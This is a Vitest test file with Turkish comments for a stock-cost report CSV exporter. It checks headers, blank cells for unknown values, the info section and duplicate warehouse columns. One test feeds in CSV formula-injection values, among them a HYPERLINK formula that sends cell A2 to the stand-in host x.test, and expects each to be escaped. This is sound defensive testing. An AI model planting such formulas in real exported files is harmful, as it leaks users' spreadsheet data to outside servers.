/**
 * stokMaliyetCsv.test.ts — stok maliyet dökümünün CSV'si (08.12.2026): bilinmeyen değer BOŞ hücre (0 değil), depo sütunları
 * dökümdeki depolardan, başlıklar yılı taşır, «Bilgi» bölümü toplamları ve uyarıları satır satır yazar. İnceleme 1 (SK8 / SK9):
 * TEK dosya (üstte Bilgi, altta satırlar), formül koruması, aynı adlı depo, sütun kayması (her hücre kendi alanından).
 */
import { describe, expect, it } from 'vitest';
import Papa from 'papaparse';
import { stokDokumuMu, stokMaliyetBilgiCsv, stokMaliyetDokumuCsv, stokMaliyetSatirlariCsv, type StokDokumu } from './stokMaliyetCsv';

const DOKUM: StokDokumu = {
  depolar: [{ no: '1', ad: 'HAVALİMANI' }, { no: '2', ad: 'MERKEZ' }],
  satirlar: [
    { kod: 'VITRA-1', ad: 'Vitra Klozet, "Çift" kademeli', birim: 'ADET', grup: 'Vitrifiye', miktar: 30, depoMiktarlari: { '1': 10, '2': 20 },
      donemBasiMiktar: 5, birimMaliyet: 120, maliyetKaynagi: 'mikro-maliyet-listesi', stokDegeri: 3600, donemBasiDegeri: 600,
      sonAlisFiyati: 130, sonAlisTarihi: '2026-06-01', alisMiktari: 50, alisTutari: 5300, satisMiktari: 25, satisTutari: 4500, not: '' },
    { kod: 'X-2', ad: 'Bilinmeyenli', birim: '', grup: '', miktar: null, depoMiktarlari: { '2': 4 },
      donemBasiMiktar: null, birimMaliyet: null, maliyetKaynagi: null, stokDegeri: null, donemBasiDegeri: null,
      sonAlisFiyati: null, sonAlisTarihi: null, alisMiktari: 0, alisTutari: 0, satisMiktari: 1, satisTutari: 20, not: 'bugünkü miktar okunamadı' },
  ],
  bilgi: {
    okumaZamani: '2026-12-08T09:00:00.000Z', yil: 2026, kartSayisi: 2507, dokumdekiKart: 2, stokluKart: 1, negatifStokluKart: 0,
    maliyetiOlmayanStokluKart: 0, dovizMaliyetliKart: 0, kaynagiBelirsizMaliyetliKart: 0, kaynagiBelirsizStokDegeri: 0,
    stokDegeriToplami: 3600, donemBasiDegeriToplami: 600, donemBasiHesaplanamayanKart: 1,
    hareketSayisi: 1604, yilIciHareket: 3, evrakTipiDagilimi: { '3': 2, '4': 1 }, siniflandirilmayanHareket: 0, kartsizHareket: 0,
    alis: { miktar: 50, tutar: 5300 }, satis: { miktar: 26, tutar: 4520 },
    kaynaklar: ['Kaynak A'], yontem: ['Yöntem A', 'Yöntem B'], uyarilar: ['Uyarı A'], kaliciUyariSayisi: 1,
  },
};
const oku = (csv: string): Array<Record<string, string>> => Papa.parse<Record<string, string>>(csv, { header: true }).data;

describe('stok maliyet dökümü CSV', () => {
  it('satırlar: başlıklar yılı ve depoları taşır; değerler birebir; tırnak ve virgül içeren ad bozulmaz', () => {
    const satirlar = oku(stokMaliyetSatirlariCsv(DOKUM));
    expect(Object.keys(satirlar[0])).toEqual([
      'Stok Kodu', 'Stok Adı', 'Birim', 'Grup', 'Bugünkü Miktar', 'Depo: HAVALİMANI', 'Depo: MERKEZ', 'Dönem Başı Miktar (31.12.2025)',
      'Birim Maliyet (KDV hariç)', 'Maliyet Kaynağı', 'Stok Değeri (bugün)', 'Dönem Başı Değeri', 'Son Alış Fiyatı (KDV hariç)', 'Son Alış Tarihi',
      '2026 Alış Miktarı', '2026 Alış Tutarı (KDV hariç)', '2026 Satış Miktarı', '2026 Satış Tutarı (KDV hariç)', 'Not',
    ]);
    expect(satirlar[0]).toMatchObject({
      'Stok Kodu': 'VITRA-1', 'Stok Adı': 'Vitra Klozet, "Çift" kademeli', 'Bugünkü Miktar': '30', 'Depo: HAVALİMANI': '10', 'Depo: MERKEZ': '20',
      'Dönem Başı Miktar (31.12.2025)': '5', 'Birim Maliyet (KDV hariç)': '120', 'Maliyet Kaynağı': 'Mikro maliyet listesi', 'Stok Değeri (bugün)': '3600',
      'Son Alış Tarihi': '2026-06-01', '2026 Alış Tutarı (KDV hariç)': '5300', '2026 Satış Miktarı': '25',
    });
  });

  it('bilinmeyen değer BOŞ hücredir (0 yazılmaz); depoda kaydı olmayan kartın o depo hücresi boştur', () => {
    const x = oku(stokMaliyetSatirlariCsv(DOKUM))[1];
    expect([x['Bugünkü Miktar'], x['Depo: HAVALİMANI'], x['Dönem Başı Miktar (31.12.2025)'], x['Birim Maliyet (KDV hariç)'], x['Maliyet Kaynağı'],
      x['Stok Değeri (bugün)'], x['Dönem Başı Değeri'], x['Son Alış Fiyatı (KDV hariç)'], x['Son Alış Tarihi']]).toEqual(['', '', '', '', '', '', '', '', '']);
    expect(x['Depo: MERKEZ']).toBe('4');
    expect(x['2026 Alış Miktarı']).toBe('0');          // toplam gerçekten 0: sayıdır, boş değil
    expect(x.Not).toBe('bugünkü miktar okunamadı');
  });

  it('bilgi bölümü: toplamlar, dağılım, kaynak / yöntem / uyarı satırları', () => {
    const b = Object.fromEntries(oku(stokMaliyetBilgiCsv(DOKUM)).map(r => [r.Alan, r['Değer']]));
    expect(b).toMatchObject({
      'Okuma zamanı (UTC)': '2026-12-08T09:00:00.000Z', 'Dönem yılı': '2026', 'Stok kartı (toplam)': '2507',
      'Stok değeri bugün (KDV hariç)': '3600', 'Dönem başı stok değeri (31.12.2025; bugünkü birim maliyetle)': '600',
      '2026 alış tutarı (KDV hariç)': '5300', '2026 satış tutarı (KDV hariç)': '4520',
      '2026 içi hareketlerin evrak tipi dağılımı': '3: 2, 4: 1',
      'Kaynak 1': 'Kaynak A', 'Yöntem 1': 'Yöntem A', 'Yöntem 2': 'Yöntem B', 'Uyarı 1': 'Uyarı A',
    });
  });

  it('yanıt sınaması: success + satirlar + depolar + bilgi yoksa döküm DEĞİL (hata gövdesi dosyaya dönüşmez)', () => {
    expect(stokDokumuMu({ success: true, ...DOKUM })).toBe(true);
    expect(stokDokumuMu({ success: false, error: 'x' })).toBe(false);
    expect(stokDokumuMu({ success: true, satirlar: [] })).toBe(false);
    expect(stokDokumuMu(null)).toBe(false);
  });
});

describe('stok maliyet dökümü CSV · sütun kayması (her hücre kendi alanından)', () => {
  it('satır: 19 sütunun TAMAMI birebir (her alan ayrı değer taşır)', () => {
    expect(oku(stokMaliyetSatirlariCsv(DOKUM))[0]).toEqual({
      'Stok Kodu': 'VITRA-1', 'Stok Adı': 'Vitra Klozet, "Çift" kademeli', 'Birim': 'ADET', 'Grup': 'Vitrifiye', 'Bugünkü Miktar': '30',
      'Depo: HAVALİMANI': '10', 'Depo: MERKEZ': '20', 'Dönem Başı Miktar (31.12.2025)': '5', 'Birim Maliyet (KDV hariç)': '120',
      'Maliyet Kaynağı': 'Mikro maliyet listesi', 'Stok Değeri (bugün)': '3600', 'Dönem Başı Değeri': '600', 'Son Alış Fiyatı (KDV hariç)': '130',
      'Son Alış Tarihi': '2026-06-01', '2026 Alış Miktarı': '50', '2026 Alış Tutarı (KDV hariç)': '5300', '2026 Satış Miktarı': '25',
      '2026 Satış Tutarı (KDV hariç)': '4500', 'Not': '',
    });
  });

  it('bilgi: bütün satırlar birebir (sayaçların her biri ayrı değer)', () => {
    const AYRIK: StokDokumu = { ...DOKUM, bilgi: { ...DOKUM.bilgi, dokumdekiKart: 181, stokluKart: 97, negatifStokluKart: 7, maliyetiOlmayanStokluKart: 3,
      dovizMaliyetliKart: 11, kaynagiBelirsizMaliyetliKart: 13, kaynagiBelirsizStokDegeri: 1700.25,
      donemBasiHesaplanamayanKart: 4, yilIciHareket: 9, siniflandirilmayanHareket: 6, kartsizHareket: 8 } };
    expect(Object.fromEntries(oku(stokMaliyetBilgiCsv(AYRIK)).map(r => [r.Alan, r['Değer']]))).toEqual({
      'Okuma zamanı (UTC)': '2026-12-08T09:00:00.000Z', 'Dönem yılı': '2026', 'Stok kartı (toplam)': '2507',
      'Dökümdeki kart (miktarı sıfır olmayan ya da yıl içinde hareketli)': '181', 'Stoklu kart': '97', 'Negatif stoklu kart': '7',
      'Stoklu olup birim maliyeti olmayan kart': '3', 'Maliyeti TL dışı stoklu kart (stok değerine girmedi)': '11',
      'Stok değeri bugün (KDV hariç)': '3600',
      "Maliyeti Mikro'dan doğrulanmayan kart (stok değerinin içinde)": '13', "Maliyeti Mikro'dan doğrulanmayan kartların stok değeri": '1700.25',
      'Dönem başı stok değeri (31.12.2025; bugünkü birim maliyetle)': '600', 'Dönem başı hesaplanamayan kart': '4',
      '2026 alış miktarı': '50', '2026 alış tutarı (KDV hariç)': '5300', '2026 satış miktarı': '26', '2026 satış tutarı (KDV hariç)': '4520',
      'Stok hareketi (aynadaki toplam)': '1604', '2026 içi hareket': '9', '2026 içi hareketlerin evrak tipi dağılımı': '3: 2, 4: 1',
      'Sınıflandırılmayan hareket': '6', 'Stok kartı bulunamayan hareket': '8',
      'Kaynak 1': 'Kaynak A', 'Yöntem 1': 'Yöntem A', 'Yöntem 2': 'Yöntem B', 'Uyarı 1': 'Uyarı A',
    });
  });

  it('maliyet kaynağı adları: üç kaynağın üçü de ayrı etiket (Mikro etiketi doğrulanmayan karta verilmez)', () => {
    const kaynaklar = (['mikro-maliyet-listesi', 'kart-belirsiz', 'alis-ortalamasi'] as const).map(k =>
      oku(stokMaliyetSatirlariCsv({ ...DOKUM, satirlar: [{ ...DOKUM.satirlar[0], maliyetKaynagi: k }] }))[0]['Maliyet Kaynağı']);
    expect(kaynaklar).toEqual(['Mikro maliyet listesi', "Stok kartı (Mikro'dan doğrulanmadı)", 'Yıl içi alış ortalaması']);
  });
});

describe('stok maliyet dökümü CSV · SK8: formül koruması, tek dosya, aynı adlı depo', () => {
  it('formül koruması: =, +, -, @ ile başlayan METİN hücresi kesme işaretiyle başlar (Excel formül saymaz); sayı hücresi dokunulmaz', () => {
    const d: StokDokumu = {
      ...DOKUM,
      satirlar: [
        { ...DOKUM.satirlar[0], kod: '=HYPERLINK("http://x.test/?"&A2,"VITRA")', ad: '+GF+ PVC BORU', miktar: -5 },
        { ...DOKUM.satirlar[0], kod: '@KOD', ad: '-5 DERECE ANTİFRİZ' },
      ],
      bilgi: { ...DOKUM.bilgi, uyarilar: ['=1+1'] },
    };
    const [a, b] = oku(stokMaliyetSatirlariCsv(d));
    expect([a['Stok Kodu'], a['Stok Adı'], b['Stok Kodu'], b['Stok Adı']])
      .toEqual([`'=HYPERLINK("http://x.test/?"&A2,"VITRA")`, `'+GF+ PVC BORU`, `'@KOD`, `'-5 DERECE ANTİFRİZ`]);
    expect(a['Bugünkü Miktar']).toBe('-5');   // sayı: eksi miktar olduğu gibi (kesme YOK)
    const bilgi = Object.fromEntries(oku(stokMaliyetBilgiCsv(d)).map(r => [r.Alan, r['Değer']]));
    expect(bilgi['Uyarı 1']).toBe(`'=1+1`);
  });

  it('tek dosya: üstte «Bilgi» (Alan / Değer, uyarılar dâhil), BOŞ SATIR, altta kart satırları; iki parça ayrı üreticilerle birebir', () => {
    const parcalar = stokMaliyetDokumuCsv(DOKUM).split('\r\n\r\n');
    expect(parcalar).toHaveLength(2);
    expect(parcalar[0]).toBe(stokMaliyetBilgiCsv(DOKUM));
    expect(parcalar[1]).toBe(stokMaliyetSatirlariCsv(DOKUM));
    expect(parcalar[0].startsWith('Alan,Değer\r\n')).toBe(true);
    expect(parcalar[0]).toContain('Uyarı 1,Uyarı A');
    expect(parcalar[1].startsWith('Stok Kodu,Stok Adı,')).toBe(true);
  });

  it('aynı adlı iki depo ayrı sütundur (başlığa depo no eklenir); miktar kaybolmaz; çakışmayan depo başlığı AYNI kalır', () => {
    const d: StokDokumu = { ...DOKUM, depolar: [{ no: '1', ad: 'MERKEZ' }, { no: '4', ad: 'MERKEZ' }, { no: '7', ad: 'ŞUBE' }],
      satirlar: [{ ...DOKUM.satirlar[0], miktar: 10, depoMiktarlari: { '1': 6, '4': 3, '7': 1 } }] };
    const p = Papa.parse<Record<string, string>>(stokMaliyetSatirlariCsv(d), { header: true });
    expect((p.meta.fields ?? []).filter(f => f.startsWith('Depo: '))).toEqual(['Depo: MERKEZ (no 1)', 'Depo: MERKEZ (no 4)', 'Depo: ŞUBE']);
    expect([p.data[0]['Depo: MERKEZ (no 1)'], p.data[0]['Depo: MERKEZ (no 4)'], p.data[0]['Depo: ŞUBE']]).toEqual(['6', '3', '1']);
  });
});
